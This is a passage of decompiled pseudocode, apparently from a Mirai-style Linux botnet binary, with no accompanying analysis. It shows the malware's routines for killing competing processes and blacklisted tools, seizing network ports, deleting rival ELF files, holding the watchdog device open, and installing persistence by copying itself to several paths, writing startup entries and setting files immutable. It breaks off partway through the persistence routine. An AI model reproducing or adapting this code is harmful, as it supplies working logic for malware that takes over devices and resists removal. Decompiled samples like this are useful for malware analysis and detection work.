    __format = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2904;
    puVar5 = auStack_a48;
    do {
      iVar2 = *(int *)(puVar5 + 0xc);
      if (iVar2 != 0) {
        if ((*(uint *)(puVar5 + 4) & 0x40000000) == 0) {
          __s = puVar5 + 0x10;
          uVar3 = util_strlen(__s);
          iVar2 = util_stristr(__s,uVar3,local_38 + -0x7584);
          if (iVar2 == -1) {
            iVar2 = (*local_40)(__s);
            if (iVar2 == 0) {
              __s1 = strrchr(__s,0x2e);
              puVar7 = (undefined4 *)PTR_g_suspicious_ext_00090180;
              if (__s1 == (char *)0x0) goto LAB_00030560;
              do {
                if ((char *)*puVar7 == (char *)0x0) goto LAB_00030560;
                iVar2 = strcasecmp(__s1,(char *)*puVar7);
                puVar7 = puVar7 + 1;
              } while (iVar2 != 0);
            }
            local_3c = &local_48;
            for (piVar6 = (int *)PTR_g_watch_dirs_00090188; *piVar6 != 0; piVar6 = piVar6 + 1) {
              snprintf(acStack_248,0x200,__format,*piVar6,__s);
              iVar2 = (*local_40)(__s);
              if (iVar2 != 0) {
LAB_0003070c:
                (*(code *)PTR_unlink_0008ffb8)(acStack_248);
                break;
              }
              iVar2 = open(acStack_248,0);
              if (-1 < iVar2) {
                local_30 = iVar2;
                local_34 = (*(code *)PTR_read_0008ffb4)(iVar2,local_3c,4);
                (*(code *)PTR_close_0008fecc)(local_30);
                if ((((3 < local_34) && (local_48 == '\x7f')) && (local_47 == 'E')) &&
                   ((local_46 == 'L' && (local_45 == 'F')))) goto LAB_0003070c;
              }
            }
          }
        }
LAB_00030560:
        iVar2 = *(int *)(puVar5 + 0xc);
      }
      iVar4 = iVar4 + 0x10 + iVar2;
      puVar5 = auStack_a48 + iVar4;
    } while (iVar4 < iVar1);
  }
  return;
}

// ---- ntk_group_kill @ 00031f2c ----

void ntk_group_kill(undefined4 param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char acStack_2028 [4096];
  char local_1028 [4100];
  
  iVar1 = (*(code *)PTR_getpgid_000901a4)();
  if ((1 < iVar1) && (iVar2 = (*(code *)PTR_getpgrp_000901a8)(), iVar2 != iVar1)) {
    kill(-iVar1,9);
  }
  ntk_kill_repeatedly(param_1);
  iVar1 = ntk_read_exe_constprop_0(param_1,local_1028);
  if ((iVar1 != 0) && (local_1028[0] != '\0')) {
    iVar1 = ntk_ppid(param_1);
    iVar2 = 9;
    while ((iVar2 = iVar2 + -1, 1 < iVar1 && (iVar2 != 0))) {
      iVar3 = ntk_read_exe_constprop_0(iVar1,acStack_2028);
      if ((iVar3 != 0) && (iVar3 = strcmp(acStack_2028,local_1028), iVar3 == 0)) {
        ntk_kill_repeatedly(iVar1);
        ntk_ring_add(iVar1);
      }
      iVar1 = ntk_ppid(iVar1);
    }
  }
  return;
}

// ---- ntk_kill_everything @ 000320d8 ----

void ntk_kill_everything(int param_1)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  uint uVar4;
  char *__nptr;
  int iVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  int local_50b8 [4096];
  char local_10b8 [4096];
  char acStack_b8 [128];
  code *local_38;
  code *local_34;
  char *local_30;
  
  ntk_group_kill();
  puVar2 = PTR_DAT_0008ffd0;
  local_38 = (code *)(PTR_LAB_00090124 + -0xa7c);
  local_34 = (code *)(PTR_LAB_00090124 + -0x2510);
  local_50b8[0] = param_1;
  iVar5 = 1;
  iVar8 = 0;
  piVar7 = local_50b8;
  do {
    iVar6 = *piVar7;
    iVar8 = iVar8 + 1;
    if (iVar6 < 1) {
LAB_00032280:
      bVar1 = iVar8 < iVar5;
    }
    else {
      (*local_38)(iVar6);
      local_30 = acStack_b8;
      snprintf(local_30,0x80,puVar2 + -0x708c,iVar6,iVar6);
      __nptr = local_10b8;
      iVar3 = (*local_34)(local_30,__nptr,0x1000);
      bVar1 = iVar8 < iVar5;
      if (0 < iVar3) {
        while (*__nptr != '\0') {
          while( true ) {
            uVar4 = (int)*__nptr - 9;
            if (0x17 < (uVar4 & 0xff)) break;
            if ((-0x800014 >> (uVar4 & 0x1f) & 1U) != 0) goto LAB_00032208;
            __nptr = __nptr + 1;
          }
          bVar1 = iVar8 < iVar5;
          if (*__nptr == 0) goto LAB_00032284;
LAB_00032208:
          iVar3 = atoi(__nptr);
          if (((1 < iVar3) && (iVar6 != iVar3)) && (iVar5 < 0x1000)) {
            local_50b8[iVar5] = iVar3;
            iVar5 = iVar5 + 1;
          }
          while ((uVar4 = (int)*__nptr - 9, *__nptr != 0 &&
                 ((0x17 < (uVar4 & 0xff) || ((0x800013U >> (uVar4 & 0x1f) & 1) == 0))))) {
            __nptr = __nptr + 1;
          }
        }
        goto LAB_00032280;
      }
    }
LAB_00032284:
    piVar7 = piVar7 + 1;
    if (!bVar1) {
      return;
    }
  } while( true );
}

// ---- do_chattr_bin.constprop.0 @ 000328b0 ----

void do_chattr_bin_constprop_0(char *param_1)

{
  __pid_t __pid;
  int __fd;
  
  __pid = fork();
  if (__pid == 0) {
    __fd = open(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,2);
    if (__fd != -1) {
      dup2(__fd,0);
      dup2(__fd,1);
      dup2(__fd,2);
      if (2 < __fd) {
        close(__fd);
      }
    }
    execl(param_1,PTR_DAT_0008ffd0 + -0x7524,PTR_DAT_0008ffd0 + -0x704c,PTR_PTR_0008ff24 + 0x7160,0)
    ;
    _exit(0);
  }
  if (0 < __pid) {
    waitpid(__pid,(int *)0x0,1);
    return;
  }
  return;
}

// ---- safe_kill @ 00033f3c ----

void safe_kill(int param_1,__pid_t param_2)

{
  long lVar1;
  int *piVar2;
  
  if (-1 < param_1) {
    lVar1 = syscall(0x1148,param_1,9,0,0);
    if (lVar1 == 0) goto LAB_00033f78;
    piVar2 = __errno_location();
    if (*piVar2 == 3) {
      return;
    }
  }
  kill(param_2,9);
LAB_00033f78:
  kill_process_tree(param_2);
  return;
}

// ---- killer_kill_cooldown @ 00034eb4 ----

undefined4 killer_kill_cooldown(byte *param_1,int param_2)

{
  uint *puVar1;
  uint extraout_v1;
  int iVar2;
  byte *pbVar3;
  int iVar4;
  uint *puVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  
  uVar8 = 0x1505;
  for (pbVar3 = param_1; 0 < (int)(param_1 + (param_2 - (int)pbVar3)); pbVar3 = pbVar3 + 1) {
    uVar8 = (uint)*pbVar3 ^ uVar8 * 0x21;
  }
  __time64(0);
  iVar2 = 0;
  iVar4 = 0;
  puVar1 = (uint *)(PTR_DAT_00090148 + -0x3c68);
  uVar7 = *(uint *)(PTR_DAT_00090148 + -0x3c64);
  puVar5 = puVar1;
  do {
    uVar6 = puVar5[1];
    if ((*puVar5 == uVar8) && ((int)(extraout_v1 - uVar6) < 0x3c)) {
      return 1;
    }
    if ((int)uVar6 < (int)uVar7) {
      iVar2 = iVar4;
      uVar7 = uVar6;
    }
    iVar4 = iVar4 + 1;
    puVar5 = puVar5 + 2;
  } while (iVar4 != 0x20);
  puVar1[iVar2 * 2] = uVar8;
  (puVar1 + iVar2 * 2)[1] = extraout_v1;
  return 0;
}

// ---- killer_kill_by_port @ 00034f90 ----

undefined4 killer_kill_by_port(uint16_t param_1)

{
  undefined2 extraout_var;
  uint16_t uVar3;
  int iVar1;
  __pid_t _Var2;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_38 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  local_28 = 0;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  uVar3 = ntohs(param_1);
  local_18 = CONCAT22(extraout_var,uVar3);
  iVar1 = find_listen_inode_file(PTR_DAT_0008ffd0 + -0x6ee0,local_18,&local_38);
  if ((((iVar1 != 0) &&
       (iVar1 = find_listen_inode_file(PTR_DAT_0008ffd0 + -0x6ed0,local_18,&local_38), iVar1 != 0))
      && (iVar1 = find_listen_inode_file
                            (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2968,local_18,
                             &local_38), iVar1 != 0)) &&
     (iVar1 = find_listen_inode_file(PTR_DAT_0008ffd0 + -0x6ec0,local_18,&local_38), iVar1 != 0)) {
    return 0;
  }
  _Var2 = getpid();
  kill_inode_owner(&local_38,_Var2);
  return 1;
}

// ---- killer_prepare_scan @ 00035400 ----

void killer_prepare_scan(void)

{
  undefined *puVar1;
  undefined *puVar2;
  ssize_t sVar3;
  
  puVar2 = PTR_DAT_00090148;
  puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  if (*(int *)(PTR_DAT_00090148 + -0x4c70) == 0) {
    *(undefined4 *)(PTR_DAT_00090148 + -0x4c70) = 1;
    sVar3 = readlink(puVar1 + -0x2a90,puVar2 + -0x4c68,0xfff);
    puVar1 = PTR_DAT_00090148;
    *(ssize_t *)(PTR_DAT_00090148 + -0x4c6c) = sVar3;
    if (sVar3 < 1) {
      *(undefined4 *)(puVar1 + -0x4c6c) = 0;
      puVar2[-0x4c68] = 0;
    }
    else {
      puVar2[sVar3 + -0x4c68] = 0;
    }
  }
  return;
}

// ---- killer_scan_once @ 00035488 ----

void killer_scan_once(void)

{
  bool bVar1;
  code *pcVar2;
  DIR *__dirp;
  dirent64 *pdVar3;
  int iVar4;
  __pid_t _Var5;
  int iVar6;
  code *pcVar7;
  ssize_t sVar8;
  ssize_t sVar9;
  char *pcVar10;
  code *pcVar11;
  char *pcVar12;
  int *piVar13;
  char *__nptr;
  code *pcVar14;
  undefined *puVar15;
  char local_5060 [8192];
  undefined1 auStack_3060 [4086];
  char acStack_206a [10];
  char acStack_2060 [4096];
  char acStack_1060 [4095];
  char acStack_61 [33];
  code *local_40;
  code *local_3c;
  undefined *local_38;
  undefined *local_34;
  char *local_30;
  
  if (*(int *)(PTR_DAT_00090148 + -0x4c70) == 0) {
    killer_prepare_scan();
  }
  __dirp = opendir(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2918);
  if (__dirp == (DIR *)0x0) {
    return;
  }
  local_38 = PTR_DAT_0008ffd0;
  puVar15 = PTR_DAT_0008ffd0 + -0x7754;
  local_34 = PTR_DAT_0008ffd0 + -0x7570;
LAB_0003552c:
  do {
    do {
      pdVar3 = readdir64(__dirp);
      if (pdVar3 == (dirent64 *)0x0) {
        closedir(__dirp);
        return;
      }
      __nptr = pdVar3->d_name;
    } while (((8 < (byte)(pdVar3->d_name[0] - 0x31U)) || (iVar4 = atoi(__nptr), iVar4 == 1)) ||
            (_Var5 = getpid(), _Var5 == iVar4));
    _Var5 = getppid();
  } while (_Var5 == iVar4);
  iVar6 = util_strcpy(local_5060,local_38 + -0x7754);
  pcVar12 = local_5060 + iVar6;
  iVar6 = util_strcpy(pcVar12,__nptr);
  util_strcpy(pcVar12 + iVar6,PTR_DAT_0008ffd0 + -0x7730);
  pcVar7 = (code *)open(local_5060,0);
  if (-1 < (int)pcVar7) {
    local_40 = pcVar7;
    sVar8 = read((int)pcVar7,acStack_61 + 1,0x1f);
    close((int)local_40);
    if (sVar8 < 1) {
      acStack_61[1] = '\0';
    }
    else {
      if (acStack_61[sVar8] == '\n') {
        sVar8 = sVar8 + -1;
      }
      acStack_61[sVar8 + 1] = '\0';
    }
  }
  piVar13 = (int *)PTR_g_tool_blacklist_000901ec;
  if (acStack_61[1] == '\0') goto LAB_000356c4;
  do {
    if (*piVar13 == 0) goto LAB_000356c4;
    iVar6 = util_strcmp(acStack_61 + 1);
    piVar13 = piVar13 + 1;
  } while (iVar6 == 0);
  local_40 = (code *)syscall(0x1152,iVar4,0);
  safe_kill(local_40,iVar4);
  pcVar7 = local_40;
  goto joined_r0x00035ab8;
LAB_000356c4:
  iVar6 = util_strcpy(acStack_1060,puVar15);
  pcVar12 = acStack_1060 + iVar6;
  iVar6 = util_strcpy(pcVar12,__nptr);
  util_strcpy(pcVar12 + iVar6,PTR_DAT_0008ffd0 + -0x7094);
  sVar8 = readlink(acStack_1060,acStack_2060,0xfff);
  if (0 < sVar8) {
    acStack_2060[sVar8] = '\0';
    memcpy(local_5060,local_34,0xb);
    bVar1 = false;
    if (10 < sVar8) {
      pcVar12 = acStack_2060 + sVar8 + -10;
      iVar6 = util_strcmp(pcVar12,local_5060);
      if (iVar6 == 0) {
        bVar1 = false;
      }
      else {
        *pcVar12 = '\0';
        bVar1 = true;
        sVar8 = sVar8 + -10;
      }
    }
    iVar6 = util_stristr(acStack_2060,sVar8,PTR_DAT_0008ffd0 + -0x6eb0);
    if (((iVar6 == -1) &&
        ((*(int *)(PTR_DAT_00090148 + -0x4c6c) < 1 ||
         (iVar6 = util_strcmp(acStack_2060,PTR_DAT_00090148 + -0x4c68), iVar6 == 0)))) &&
       (iVar6 = is_system_path(acStack_2060,sVar8), iVar6 == 0)) {
      local_40 = (code *)(PTR_LAB_00090124 + -0x2588);
      local_30 = (char *)is_malware_exe(acStack_2060,sVar8);
      if (local_30 == (char *)0x0) {
        iVar6 = util_strcpy(auStack_3060,puVar15);
        local_3c = (code *)(auStack_3060 + iVar6);
        iVar6 = util_strcpy(local_3c,__nptr);
        util_strcpy(local_3c + iVar6,PTR_DAT_0008ffd0 + -0x7720);
        local_3c = (code *)(PTR_LAB_00090124 + -0x2510);
        iVar6 = slurp_file(auStack_3060,local_5060,0x2000);
        pcVar12 = local_5060;
        for (pcVar10 = local_30; (int)pcVar10 < iVar6; pcVar10 = pcVar10 + 1) {
          if (*pcVar12 == '\0') {
            *pcVar12 = ' ';
          }
          pcVar12 = pcVar12 + 1;
        }
        if ((iVar6 < 1) || (iVar6 = (*local_40)(local_5060), iVar6 == 0)) {
          iVar6 = util_strcpy(auStack_3060,puVar15);
          local_30 = auStack_3060 + iVar6;
          iVar6 = util_strcpy(local_30,__nptr);
          util_strcpy(local_30 + iVar6,PTR_DAT_0008ffd0 + -0x7068);
          iVar6 = (*local_3c)(auStack_3060,local_5060,0x2000);
          if (((iVar6 < 1) || (iVar6 = (*local_40)(local_5060,iVar6), iVar6 == 0)) &&
             (((!bVar1 && (iVar6 = is_ephemeral_image(acStack_2060,sVar8), iVar6 == 0)) &&
              (pcVar7 = (code *)is_suspicious_location(acStack_2060,sVar8), pcVar7 == (code *)0x0)))
             ) {
            local_3c = pcVar7;
            iVar6 = util_strcpy(auStack_3060,puVar15);
            local_40 = (code *)(auStack_3060 + iVar6);
            iVar6 = util_strcpy(local_40,__nptr);
            util_strcpy(local_40 + iVar6,PTR_DAT_0008ffd0 + -0x6f9c);
            pcVar7 = (code *)open(auStack_3060,0);
            if (-1 < (int)pcVar7) {
              local_40 = pcVar7;
              sVar9 = read((int)pcVar7,local_5060,0xfff);
              close((int)local_40);
              if (0 < sVar9) {
                pcVar11 = (code *)(PTR_DAT_0008ffd0 + -0x6f90);
                pcVar7 = local_3c;
                pcVar2 = local_3c;
LAB_00035b10:
                do {
                  pcVar14 = pcVar2;
                  if ((int)pcVar14 < sVar9) {
                    pcVar2 = pcVar14 + 1;
                    if (local_5060[(int)pcVar14] != '\0') goto LAB_00035b10;
                  }
                  if ((0xb < (int)pcVar14 - (int)pcVar7) &&
                     (local_40 = pcVar11, iVar6 = util_stristr(local_5060 + (int)pcVar7),
                     pcVar11 = local_40, iVar6 != -1)) goto LAB_00035b7c;
                  pcVar7 = pcVar14 + 1;
                  pcVar2 = pcVar7;
                } while ((int)pcVar7 < sVar9);
              }
            }
            goto LAB_0003552c;
          }
        }
      }
LAB_00035b7c:
      iVar6 = killer_kill_cooldown(acStack_2060,sVar8);
      if (iVar6 == 0) {
        pcVar7 = (code *)syscall(0x1152,iVar4,0);
        if ((!bVar1) && (iVar6 = is_ephemeral_image(acStack_2060,sVar8), iVar6 == 0)) {
          unlink(acStack_2060);
        }
        safe_kill(pcVar7,iVar4);
joined_r0x00035ab8:
        if (-1 < (int)pcVar7) {
          close((int)pcVar7);
        }
      }
    }
  }
  goto LAB_0003552c;
}

// ---- poll_netlink @ 00035c60 ----

void poll_netlink(uint param_1)

{
  undefined *puVar1;
  void *pvVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  uint *__buf;
  uint uVar7;
  int *piVar8;
  uint local_12e0 [1024];
  undefined4 local_2e0;
  undefined1 auStack_2dc [508];
  int aiStack_e0 [32];
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 *local_30;
  
  local_3c = 2;
  local_40 = 0;
  local_34 = 0;
  local_38 = 0;
  pvVar2 = memset(aiStack_e0,0,0x80);
  __buf = local_12e0;
  aiStack_e0[param_1 >> 5] = 1 << (param_1 & 0x1f);
  iVar3 = __select_time64(param_1 + 1,pvVar2,0,0,&local_40);
  if ((0 < iVar3) &&
     (uVar4 = recv(param_1,__buf,0x1000,0), puVar1 = PTR_DAT_0008ffd0, 0 < (int)uVar4)) {
    for (; (0xf < uVar4 && ((0xf < *__buf && (*__buf <= uVar4))));
        __buf = (uint *)((int)__buf + uVar7)) {
      if (*(short *)(__buf + 1) == 3) {
        if (__buf[9] == 2) {
          uVar7 = __buf[0xd];
        }
        else {
          if (__buf[9] != 1) goto LAB_00035f98;
          uVar7 = __buf[0xf];
        }
        if (((1 < (int)uVar7) && (uVar5 = getpid(), uVar7 != uVar5)) &&
           (uVar5 = getppid(), uVar7 != uVar5)) {
          if (__buf[9] == 2) {
            local_60 = 0;
            local_5c = 0;
            local_58 = 0;
            local_54 = 0;
            local_50 = 0;
            local_4c = 0;
            local_48 = 0;
            local_44 = 0;
            read_comm_by_pid(uVar7,&local_60,0x20);
            if (local_60._0_1_ != '\0') {
              uVar6 = util_strlen(&local_60);
              iVar3 = util_stristr(&local_60,uVar6,puVar1 + -0x7584);
              if (iVar3 == -1) {
                local_2e0 = 0;
                memset(auStack_2dc,0,0x1fc);
                local_30 = &local_2e0;
                iVar3 = ntk_read_cmdline(uVar7,local_30,0x200);
                piVar8 = (int *)PTR_g_tool_blacklist_000901ec;
                if (((iVar3 < 1) ||
                    (iVar3 = ntk_our_tree(uVar7), piVar8 = (int *)PTR_g_tool_blacklist_000901ec,
                    iVar3 != 0)) ||
                   (iVar3 = ntk_hostile_intent(uVar7,local_30),
                   piVar8 = (int *)PTR_g_tool_blacklist_000901ec, iVar3 == 0)) {
                  do {
                    if (*piVar8 == 0) goto LAB_00035ef4;
                    iVar3 = util_strcmp(&local_60);
                    piVar8 = piVar8 + 1;
                  } while (iVar3 == 0);
                }
                else {
                  ntk_kick_session(uVar7);
                }
                kill(uVar7,9);
              }
              goto LAB_00035f98;
            }
          }
LAB_00035ef4:
          killer_scan_once();
        }
      }
LAB_00035f98:
      uVar7 = *__buf + 3 & 0xfffffffc;
      uVar4 = uVar4 - uVar7;
    }
  }
  return;
}

// ---- killer_init @ 00035fd8 ----

void killer_init(void)

{
  uint16_t __hostshort;
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  __pid_t _Var4;
  uint16_t uVar10;
  int iVar5;
  int iVar6;
  ssize_t sVar7;
  uint uVar8;
  long lVar9;
  undefined *__buf;
  uint16_t *__optval;
  uint16_t *puVar11;
  code *pcVar12;
  char *__name;
  uint uVar13;
  int *piVar14;
  undefined1 local_68 [4];
  undefined4 local_64;
  undefined *local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined1 auStack_4c [4];
  uint16_t local_48 [8];
  undefined4 local_38 [2];
  code *local_30;
  int local_2c;
  
  _Var4 = fork();
  *(__pid_t *)(PTR_PTR_0008ff24 + -0x248) = _Var4;
  if ((_Var4 < 1) && (_Var4 != -1)) {
    sleep(5);
    puVar11 = local_48;
    __optval = local_48 + 6;
    killer_prepare_scan();
    local_48[0] = 0x17;
    local_48[1] = 0x913;
    local_48[2] = 0x15b3;
    local_48[3] = 0x1d7b;
    local_48[4] = 0x915f;
    local_48[5] = 0xce85;
    local_30 = (code *)PTR_killer_kill_by_port_000901e4;
    do {
      __hostshort = *puVar11;
      local_48[6] = 0;
      local_48[7] = 1;
      uVar10 = htons(__hostshort);
      (*local_30)(uVar10);
      local_64._0_1_ = '\0';
      local_64._1_1_ = '\0';
      local_64._2_1_ = '\0';
      local_64._3_1_ = '\0';
      local_60 = (undefined *)0x0;
      local_5c._0_1_ = '\0';
      local_5c._1_1_ = '\0';
      local_5c._2_1_ = '\0';
      local_5c._3_1_ = '\0';
      local_68[2] = '\0';
      local_68[3] = '\0';
      local_68._0_2_ = 2;
      local_68._2_2_ = htons(__hostshort);
      iVar5 = socket(2,2,0);
      if (iVar5 != -1) {
        local_2c = iVar5;
        setsockopt(iVar5,0xffff,4,__optval,4);
        iVar5 = bind(local_2c,(sockaddr *)local_68,0x10);
        if (iVar5 < 0) {
          close(local_2c);
        }
        else {
          listen(local_2c,1);
        }
      }
      local_38[0] = 1;
      local_48[6] = 0;
      local_48[7] = 0;
      iVar5 = socket(10,2,0);
      if (iVar5 != -1) {
        setsockopt(iVar5,0xffff,4,local_38,4);
        setsockopt(iVar5,0x29,0x1a,__optval,4);
        local_64._0_1_ = '\0';
        local_64._1_1_ = '\0';
        local_64._2_1_ = '\0';
        local_64._3_1_ = '\0';
        local_60 = (undefined *)0x0;
        local_5c._0_1_ = '\0';
        local_5c._1_1_ = '\0';
        local_5c._2_1_ = '\0';
        local_5c._3_1_ = '\0';
        local_58 = 0;
        local_54 = 0;
        local_50 = 0;
        local_68[2] = '\0';
        local_68[3] = '\0';
        local_68._0_2_ = 10;
        local_68._2_2_ = htons(__hostshort);
        iVar6 = bind(iVar5,(sockaddr *)local_68,0x1c);
        if (iVar6 < 0) {
          close(iVar5);
        }
        else {
          listen(iVar5,1);
        }
      }
      puVar2 = PTR_DAT_00090148;
      puVar11 = puVar11 + 1;
    } while (puVar11 != __optval);
    local_68 = (undefined1  [4])(PTR_DAT_0008ffd0 + -0x6ea0);
    local_64 = PTR_DAT_0008ffd0 + -0x6e90;
    local_60 = PTR_DAT_0008ffd0 + -0x6e80;
    local_48[6] = 0;
    local_48[7] = 1;
    __buf = PTR_DAT_0008ffd0 + -0x6e6c;
    pcVar12 = (code *)local_68;
    do {
      iVar5 = open(*(char **)pcVar12,2);
      if (-1 < iVar5) {
        ioctl(iVar5,0x40045704,__optval);
        write(iVar5,__buf,1);
        iVar6 = *(int *)(puVar2 + -0x4c84);
        if (iVar6 < 4) {
          *(int *)(puVar2 + -0x4c84) = iVar6 + 1;
          *(int *)(puVar2 + iVar6 * 4 + -0x4c80) = iVar5;
        }
      }
      puVar3 = PTR_DAT_00090148;
      puVar1 = PTR_DAT_0008ffd0;
      pcVar12 = pcVar12 + 4;
    } while ((code *)&local_5c != pcVar12);
    __name = PTR_DAT_0008ffd0 + -0x76e0;
    do {
      killer_scan_once();
      pcVar12 = (code *)open(puVar1 + -0x76e0,0);
      if (-1 < (int)pcVar12) {
        local_30 = pcVar12;
        sVar7 = read((int)pcVar12,local_68,0x20);
        close((int)local_30);
        if (7 < sVar7) {
          local_30 = (code *)auStack_4c;
          pcVar12 = (code *)local_68;
          do {
            uVar13 = *(uint *)pcVar12;
            if (((1 < uVar13) && (uVar8 = getpid(), uVar13 != uVar8)) &&
               (lVar9 = syscall(0x1152,*(uint *)pcVar12,0), -1 < lVar9)) {
              local_2c = lVar9;
              safe_kill(lVar9,*(uint *)pcVar12);
              close(local_2c);
            }
            pcVar12 = pcVar12 + 4;
          } while (pcVar12 != local_30);
          unlink(__name);
        }
      }
      piVar14 = (int *)(puVar3 + -0x4c80);
      scan_rogue_systemd_services();
      local_68 = (undefined1  [4])0x0;
      for (iVar5 = 0; iVar5 < *(int *)(puVar3 + -0x4c84); iVar5 = iVar5 + 1) {
        if (-1 < *piVar14) {
          ioctl(*piVar14,0x40045705,local_68);
        }
        piVar14 = piVar14 + 1;
      }
      sleep(5);
    } while( true );
  }
  return;
}

// ---- killer_kill @ 00036544 ----

void killer_kill(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_PTR_0008ff24;
  if (0 < *(int *)(PTR_PTR_0008ff24 + -0x248)) {
    kill(*(int *)(PTR_PTR_0008ff24 + -0x248),9);
    *(undefined4 *)(puVar1 + -0x248) = 0xffffffff;
  }
  return;
}

// ---- locker_kill @ 0003691c ----

void locker_kill(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_PTR_0008ff24;
  if (0 < *(int *)(PTR_PTR_0008ff24 + -0x24c)) {
    locker_restore_tools();
    kill(*(__pid_t *)(puVar1 + -0x24c),9);
    *(undefined4 *)(puVar1 + -0x24c) = 0xffffffff;
  }
  return;
}

// ---- nd_persist_install @ 0003698c ----

void nd_persist_install(void)

{
  undefined *puVar1;
  undefined *puVar2;
  ssize_t sVar3;
  int iVar4;
  size_t sVar5;
  __pid_t __pid;
  int __fd;
  code *pcVar6;
  char *pcVar7;
  char *pcVar8;
  code *pcVar9;
  undefined *puVar10;
  undefined4 *puVar11;
  int *piVar12;
  int *piVar13;
  undefined4 *puVar14;
  undefined *puVar15;
  uint in_stack_ffffd01c;
  undefined *puVar16;
  char acStack_2fd0 [104];
  uint local_2f68;
  undefined4 local_2f64;
  undefined4 local_2f58;
  undefined4 local_2f54;
  undefined4 local_fd0;
  undefined4 local_fcc;
  undefined4 local_fc8;
  undefined4 local_fc4;
  undefined4 local_fc0;
  undefined4 local_fbc;
  undefined4 local_fb8;
  undefined4 local_fb4;
  char acStack_7d0 [24];
  uint local_7b8;
  char acStack_3d0 [500];
  char acStack_1dc [404];
  code *local_48;
  code *local_44;
  code *local_40;
  int *local_3c;
  code *local_38;
  char *local_34;
  char *local_30;
  undefined4 *local_2c;
  
  puVar2 = PTR_DAT_00090148;
  sVar3 = readlink(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                   PTR_DAT_00090148 + -0x7d94,0xfff);
  if (0 < sVar3) {
    (puVar2 + -0x7d94)[sVar3] = '\0';
    pcVar7 = (char *)0x0;
    iVar4 = open(puVar2 + -0x7d94,0);
    piVar12 = (int *)PTR_g_nd_candidates_00090190;
    if (-1 < iVar4) {
      while (*piVar12 != 0) {
        nd_parent_of();
        unlock_immutable(*piVar12);
        lseek64(iVar4,(ulonglong)in_stack_ffffd01c,(int)pcVar7);
        pcVar7 = (char *)0x301;
        __fd = open((char *)*piVar12,0x301,0x1ed);
        if (__fd < 0) {
          piVar12 = piVar12 + 1;
        }
        else {
          while (pcVar7 = acStack_2fd0, sVar5 = read(iVar4,acStack_2fd0,0x2000), 0 < (int)sVar5) {
            write(__fd,acStack_2fd0,sVar5);
          }
          close(__fd);
          lock_immutable(*piVar12);
          piVar12 = piVar12 + 1;
        }
      }
      close(iVar4);
    }
    puVar10 = PTR_DAT_0008ffd0;
    iVar4 = access(PTR_DAT_0008ffd0 + -0x6e68,0);
    puVar14 = (undefined4 *)PTR_g_nd_candidates_00090190;
    if (iVar4 == 0) {
LAB_00036a8c:
      puVar10 = puVar10 + -0x6e68;
    }
    else {
      do {
        puVar11 = puVar14;
        if ((char *)*puVar11 == (char *)0x0) goto LAB_00036a8c;
        iVar4 = access((char *)*puVar11,0);
        puVar14 = puVar11 + 1;
      } while (iVar4 != 0);
      puVar10 = (undefined *)*puVar11;
    }
    iVar4 = access(PTR_DAT_0008ffd0 + -0x6e48,0);
    if (iVar4 == 0) {
      snprintf((char *)&local_fd0,0x400,PTR_DAT_0008ffd0 + -0x6e34,puVar10);
      local_40 = (code *)PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6d6c,&local_fd0);
      puVar15 = PTR_DAT_0008ffd0;
      local_48 = (code *)(PTR_LAB_00090124 + -0xf78);
      nd_run3(PTR_DAT_0008ffd0 + -0x6d2c,PTR_DAT_0008ffd0 + -0x6d3c,0);
      puVar16 = PTR_DAT_0008ffd0;
      local_44 = (code *)PTR_DAT_0008ffd0;
      (*local_48)(puVar15 + -0x6d2c,PTR_DAT_0008ffd0 + -0x6d20,PTR_DAT_0008ffd0 + -0x6d58);
      (*local_48)(puVar15 + -0x6d2c,PTR_DAT_0008ffd0 + -0x62d0,local_44 + -0x6d58);
      lock_immutable((undefined4 *)((int)local_40 + -0x6d6c));
      local_44 = (code *)PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6c8c,PTR_DAT_0008ffd0 + -0x6d18);
      (*local_48)(puVar15 + -0x6d2c,puVar16 + -0x6d20,PTR_DAT_0008ffd0 + -0x6c78);
      lock_immutable(local_44 + -0x6c8c);
      snprintf(acStack_2fd0,0x400,PTR_DAT_0008ffd0 + -0x6c60,puVar10,puVar10);
      local_44 = (code *)PTR_DAT_0008ffd0;
      nd_write(PTR_DAT_0008ffd0 + -0x6bd8,acStack_2fd0);
      (*local_48)(puVar15 + -0x6d2c,puVar16 + -0x6d20,PTR_DAT_0008ffd0 + -0x6bc4);
      lock_immutable(local_44 + -0x6bd8);
      nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6bac);
      snprintf(acStack_7d0,600,PTR_DAT_0008ffd0 + -0x6b94,puVar10);
      nd_write(PTR_DAT_0008ffd0 + -0x6b6c,acStack_7d0);
    }
    snprintf(acStack_2fd0,0x400,PTR_DAT_0008ffd0 + -0x6b44,puVar10);
    nd_ensure_dir(PTR_DAT_0008ffd0 + -0x6a2c);
    puVar15 = PTR_DAT_0008ffd0;
    nd_write(PTR_DAT_0008ffd0 + -0x6a0c,acStack_2fd0);
    chmod(puVar15 + -0x6a0c,0x1ed);
